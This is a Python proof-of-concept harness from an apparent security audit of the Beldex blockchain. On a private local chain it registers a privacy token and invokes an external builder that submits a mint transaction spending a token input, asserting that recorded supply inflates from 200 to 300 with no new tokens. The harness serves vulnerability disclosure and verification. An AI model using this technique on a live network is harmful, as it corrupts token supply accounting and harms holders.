#!/usr/bin/env python3
"""Beldex Level-2 private-regtest PoC harness (audit commit 51bdf70).

What this does, entirely on a throwaway private chain in the CI runner:
  1. Starts beldexd with --offline --fixed-difficulty=1 (no --regtest:
     that would make core::init ignore the override, see main()) and the
     integration-test hardfork override activating HF22 at height 12
     (the stock --regtest schedule replays mainnet forks and stops at HF21,
     so privacy tokens would never activate without the override; the
     daemon must be built with -DBUILD_INTEGRATION=ON). The first fork is
     at height 1, mirroring the mainnet/testnet tables (hf1 at height 1,
     hardfork.cpp): the genesis block is always version 1.0
     (generate_genesis_block), and basic_block_checks rejects it when a
     fork is already active at height 0 (minor 0 < required 1, "invalid
     version 1.0; current: 1.1").
  2. Creates a throwaway wallet (beldex-wallet-rpc --regtest), mines to it
     until it can cover registration collateral (10,000 BDX) + fees.
  3. Registers a token (initial supply 100, max 1000, 0 decimals), mines a
     confirmation, reads get_token_info + wallet token balance.
  4. Control: a normal stock mint_token of 100. Supply and spendable
     balance must both rise by 100 (100 -> 200).
  5. Vulnerable step: the custom builder (beldex-poc-mint-with-input,
     poc-l2/mint_with_input_builder.cpp) builds a mint_token tx that also
     spends one ZY input of exactly 100, declares 100, and outputs 60+40.
     The stock wallet cannot form this tx (wallet2.cpp create_transactions_2
     never selects token inputs for a mint); the builder reuses the tree's
     own construct_tx, whose 51bdf70 balance proof does not join the
     declared emission commitment into the equation for mint. Expected:
     current_supply/total_minted rise 200 -> 300 while the wallet token
     balance stays 200 -- supply accounting inflated, zero new tokens.
  Any failed assertion or builder error exits non-zero with an explicit
  message; a green run means the Level-2 proof held end-to-end.

No mainnet, no public testnet, no real BDX, no user wallet/seed.
"""
import json
import os
import subprocess
import sys
import time
import urllib.request

COIN = 1_000_000_000
DAEMON_RPC = "http://127.0.0.1:18081"
WALLET_RPC = "http://127.0.0.1:18082"
WORK = os.environ.get("POC_WORK", "/tmp/beldex-poc-l2")
BELDEXD = os.environ["BELDEXD"]
WALLET = os.environ["BELDEX_WALLET_RPC"]
BUILDER = os.environ["POC_BUILDER"]


def rpc(base, method, params=None, timeout=30):
    body = json.dumps({"jsonrpc": "2.0", "id": "0", "method": method,
                       "params": params or {}}).encode()
    req = urllib.request.Request(base + "/json_rpc", data=body,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        out = json.loads(r.read())
    if "error" in out:
        raise RuntimeError(f"{method} error: {out['error']}")
    return out.get("result", {})


def plain(base, path, params=None, timeout=30):
    body = json.dumps(params or {}).encode()
    req = urllib.request.Request(base + path, data=body,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read())


def dump_diagnostics(what):
    """Print daemon/wallet stdout + log tails so a startup failure is
    diagnosable from the harness log alone (daemon errors after log init
    go only to the log file, never to stdout)."""
    print(f"=== diagnostics after {what} failure ===", flush=True)
    seen = set()
    candidates = [WORK + "/beldexd.stdout", WORK + "/beldexd.log",
                  WORK + "/wallet.stdout", WORK + "/wallet.log"]
    for root, _dirs, files in os.walk(WORK):
        for f in files:
            if f.endswith(".log"):
                candidates.append(os.path.join(root, f))
    for path in candidates:
        if path in seen:
            continue
        seen.add(path)
        try:
            with open(path, "rb") as fh:
                lines = fh.read().decode(errors="replace").splitlines()
        except OSError as e:
            print(f"--- {path}: unreadable ({e})", flush=True)
            continue
        print(f"--- {path} (last {min(len(lines), 100)} of "
              f"{len(lines)} lines) ---", flush=True)
        for line in lines[-100:]:
            print(line, flush=True)
    print("=== end diagnostics ===", flush=True)


def wait_rpc(base, method, proc, what, timeout=180):
    end = time.time() + timeout
    while time.time() < end:
        if proc.poll() is not None:
            dump_diagnostics(what)
            raise RuntimeError(f"{what} exited early rc={proc.returncode}")
        try:
            return rpc(base, method, timeout=5)
        except Exception:
            time.sleep(1)
    raise RuntimeError(f"{what} RPC not ready in {timeout}s")


def height():
    return plain(DAEMON_RPC, "/get_height")["height"]


def mine(n, address):
    # threads_count=1 mirrors tests/network_tests daemons.py mine_blocks.
    # NOTE (run 48964911087): mining stalls at height 5, the HF12
    # activation height in our override. Root cause is in the tree, not
    # the harness: the hardcoded security-signature keypair in
    # blockchain.cpp does not match (skey 8616b3fb... at line 1799
    # derives pubkey ac288ec1..., but template signing and add_new_block
    # validation both use pkey 96069fc5...), so every non-POS block at
    # hf>=12 fails the security-signature check in add_new_block and is
    # silently rejected; the miner loops forever on height 5. There is
    # no generateblocks RPC in this tree and POS blocks need a master
    # node quorum, so no harness-only path past HF12 exists. Progress +
    # stall detection below make that failure fast and diagnosable from
    # the harness log (dump_diagnostics prints the daemon log tail).
    target = height() + n
    plain(DAEMON_RPC, "/start_mining",
          {"miner_address": address, "threads_count": 1,
           "num_blocks": n, "slow_mining": True})
    end = time.time() + 900
    last_height = height()
    last_progress = time.time()
    last_report = 0
    print(f"mining {n} blocks from height {last_height} "
          f"to {target}", flush=True)
    while height() < target:
        now = time.time()
        h = height()
        if h != last_height:
            print(f"mining progress: height {h}/{target}", flush=True)
            last_height = h
            last_progress = now
        elif now - last_report >= 30:
            print(f"mining waiting: height {h}/{target}, "
                  f"{int(now - last_progress)}s since last block",
                  flush=True)
            last_report = now
        if now - last_progress > 240:
            raise RuntimeError(
                f"mining {n} blocks stalled at height {h} "
                f"(no new block for {int(now - last_progress)}s)")
        if now > end:
            raise RuntimeError(f"mining {n} blocks timed out at {h}")
        time.sleep(2)
    plain(DAEMON_RPC, "/stop_mining")
    print(f"height={height()}", flush=True)


def token_balance(token_id):
    rpc(WALLET_RPC, "refresh")
    bal = rpc(WALLET_RPC, "get_balance", {"account_index": 0})
    for entry in bal.get("per_subaddress", []):
        for tb in entry.get("token_balances", []):
            if tb.get("token_id") == token_id:
                return tb
    return None


def start_wallet():
    # NOTE: no --rpc-ssl here: that option does not exist in this tree
    # (src/rpc/common/rpc_args.cpp defines only rpc-bind-ip; wallet RPC
    # is plain HTTP on 127.0.0.1 by default). --daemon-ssl is likewise
    # omitted: deprecated no-op unless "enabled" (wallet2.cpp:450), and
    # --daemon-address is already http://. Both flags came from aligning
    # to tests/network_tests and broke startup in run 48959487883
    # ("unrecognised option '--rpc-ssl=disabled'"). Every flag below was
    # checked against its arg_descriptor in this tree.
    args = [
        WALLET, "--regtest", "--disable-rpc-login", "--non-interactive",
        "--password", "", "--disable-rpc-long-poll",
        "--wallet-dir", WORK + "/wallets",
        "--rpc-bind-ip", "127.0.0.1", "--rpc-bind-port", "18082",
        "--daemon-address", DAEMON_RPC, "--trusted-daemon",
        "--log-file", WORK + "/wallet.log",
    ]
    print("starting wallet-rpc:", " ".join(args), flush=True)
    proc = subprocess.Popen(
        args, stdout=open(WORK + "/wallet.stdout", "ab"),
        stderr=subprocess.STDOUT)
    wait_rpc(WALLET_RPC, "get_version", proc, "wallet-rpc")
    return proc


def stop_wallet(proc):
    if proc and proc.poll() is None:
        proc.terminate()
        try:
            proc.wait(timeout=15)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait(timeout=15)


def main():
    os.makedirs(WORK + "/daemon", exist_ok=True)
    os.makedirs(WORK + "/wallets", exist_ok=True)
    # Integration hooks open <pipe>_stdin (read) and <pipe>_stdout
    # (write, lazily in write_buffered_stdout) as FIFOs; create both and
    # hold RDWR fds so neither open blocks nor fails with ENOENT.
    fifo_fds = []
    for suffix in ("_stdin", "_stdout"):
        fifo = WORK + "/pipe" + suffix
        if not os.path.exists(fifo):
            os.mkfifo(fifo)
        fifo_fds.append(os.open(fifo, os.O_RDWR))

    # NOTE: no --regtest here. With --regtest, core::init passes
    # regtest_test_options (mainnet fork replay, stops at HF21) to
    # Blockchain::init and the integration hardfork override is ignored
    # (cryptonote_core.cpp:834 `regtest ? &regtest_test_options :
    # test_options`). The override alone sets FAKECHAIN
    # (cryptonote_core.cpp:608-611), which is what activates HF22.
    # Heights start at 1, not 0: genesis is always version 1.0 and
    # basic_block_checks rejects it if hf1 is already active at
    # height 0 (minor 0 < 1); mainnet/testnet put hf1 at height 1
    # for the same reason (hardfork.cpp fork tables).
    daemon_args = [
        BELDEXD, "--offline", "--fixed-difficulty=1",
        "--dev-allow-local-ips", "--non-interactive",
        "--integration-test-hardforks-override",
        "1:1,7:2,8:3,11:4,12:5,15:6,17:7,18:8,19:9,20:10,21:11,22:12",
        "--integration-test-pipe-name", WORK + "/pipe",
        "--data-dir", WORK + "/daemon",
        "--log-file", WORK + "/beldexd.log", "--log-level", "2",
        "--p2p-bind-ip", "127.0.0.1", "--p2p-bind-port", "18080",
        "--rpc-admin", "127.0.0.1:18081",
        "--quorumnet-port", "18083",
    ]
    print("starting beldexd:", " ".join(daemon_args), flush=True)
    daemon = subprocess.Popen(
        daemon_args,
        stdout=open(WORK + "/beldexd.stdout", "wb"),
        stderr=subprocess.STDOUT)
    wallet = None
    try:
        info = wait_rpc(DAEMON_RPC, "get_info", daemon, "beldexd")
        print("daemon info:", json.dumps(info)[:300], flush=True)

        wallet = start_wallet()
        rpc(WALLET_RPC, "create_wallet",
            {"filename": "poc", "password": "", "language": "English"})
        address = rpc(WALLET_RPC, "get_address",
                      {"account_index": 0})["address"]
        print("throwaway wallet:", address, flush=True)

        # Collateral 10,000 + registration fee 1,000 + mint burn 50 + tx
        # fees; mine (HF17+ reward is 10 BDX/block before splits) until
        # unlocked balance covers it with margin.
        need = 12_500 * COIN
        for _ in range(60):
            mine(100, address)
            rpc(WALLET_RPC, "refresh")
            bal = rpc(WALLET_RPC, "get_balance", {"account_index": 0})
            unlocked = bal.get("unlocked_balance", 0)
            print(f"unlocked={unlocked / COIN:.2f} BDX", flush=True)
            if unlocked >= need:
                break
        else:
            raise RuntimeError("could not mine enough BDX for collateral")

        descriptor = json.dumps({
            "ticker": "POC2", "full_name": "PoC Level2 Token",
            "total_max_supply": 1000, "current_supply": 100,
            "decimal_point": 0, "meta_info": "private regtest PoC",
        })
        reg = rpc(WALLET_RPC, "register_privacy_token",
                  {"json_string": descriptor, "account_index": 0,
                   "priority": 0})
        token_id = reg["token_id"]
        print("registered:", json.dumps(reg), flush=True)
        mine(5, address)

        before = rpc(DAEMON_RPC, "get_token_info", {"token_id": token_id})
        print("token info after register:", json.dumps(before), flush=True)
        print("wallet token balance:", json.dumps(token_balance(token_id)),
              flush=True)
        assert before["current_supply"] == 100, before

        mint = rpc(WALLET_RPC, "mint_token",
                   {"token_id": token_id, "amount": 100, "priority": 0,
                    "account_index": 0})
        print("control mint:", json.dumps(mint), flush=True)
        mine(5, address)
        after = rpc(DAEMON_RPC, "get_token_info", {"token_id": token_id})
        print("token info after control mint:", json.dumps(after),
              flush=True)
        print("wallet token balance:", json.dumps(token_balance(token_id)),
              flush=True)
        assert after["current_supply"] == 200, after
        assert after.get("total_minted", 200) == 200, after
        bal_before = token_balance(token_id)
        print("wallet token balance after control mint:",
              json.dumps(bal_before), flush=True)
        assert bal_before and bal_before["balance"] == 200, bal_before
        print("CONTROL OK: normal mint raised supply 100 -> 200 with real "
              "new outputs.", flush=True)

        # Age the token outputs so the ZY ring has enough mature decoys
        # (only 11 ZY outputs exist on this chain: 10 register + 1 mint).
        mine(30, address)
        before = rpc(DAEMON_RPC, "get_token_info", {"token_id": token_id})
        bal_before = token_balance(token_id)
        print("POC_L2_BEFORE supply:", json.dumps(before), flush=True)
        print("POC_L2_BEFORE wallet token balance:",
              json.dumps(bal_before), flush=True)
        assert before["current_supply"] == 200, before
        assert before.get("total_minted", 200) == 200, before
        assert bal_before and bal_before["balance"] == 200, bal_before

        # Vulnerable step: custom builder spends a 100 ZY input inside a
        # mint declaring 100, outputs 60+40. The builder opens the wallet
        # file itself, so wallet-rpc must release it first.
        stop_wallet(wallet)
        wallet = None
        builder = subprocess.run(
            [BUILDER, "--wallet", WORK + "/wallets/poc",
             "--daemon", DAEMON_RPC, "--token-id", token_id,
             "--amount", "100"],
            capture_output=True, text=True, timeout=600)
        print("builder stdout:", builder.stdout, flush=True)
        print("builder stderr:", builder.stderr, flush=True)
        if builder.returncode != 0 or "POC_TX_RELAYED=" not in builder.stdout:
            raise RuntimeError(
                f"custom builder failed rc={builder.returncode}; "
                "Level 2 NOT proven")

        wallet = start_wallet()
        rpc(WALLET_RPC, "open_wallet",
            {"filename": "poc", "password": ""})
        mine(5, address)

        after = rpc(DAEMON_RPC, "get_token_info", {"token_id": token_id})
        bal_after = token_balance(token_id)
        print("POC_L2_AFTER supply:", json.dumps(after), flush=True)
        print("POC_L2_AFTER wallet token balance:",
              json.dumps(bal_after), flush=True)
        assert after["current_supply"] == 300, (
            f"expected supply 300 after vulnerable mint, got {after}")
        assert after.get("total_minted", 300) == 300, after
        assert bal_after and bal_after["balance"] == 200, (
            f"expected wallet token balance still 200, got {bal_after}")
        print("POC_L2_PROVEN: mint-with-input raised current_supply/"
              "total_minted 200 -> 300 while wallet token balance stayed "
              "200. Supply accounting inflated with zero new tokens.",
              flush=True)
        return 0
    except BaseException:
        # dump_diagnostics was previously only called from wait_rpc on
        # early process exit, so failures later in the harness (e.g.
        # the mining stall in run 48964911087) produced no daemon log
        # in the run output at all. Dump on any failure.
        dump_diagnostics("harness")
        raise
    finally:
        for proc in (wallet, daemon):
            if proc and proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=15)
                except subprocess.TimeoutExpired:
                    proc.kill()
        for fd in fifo_fds:
            os.close(fd)


if __name__ == "__main__":
    sys.exit(main())
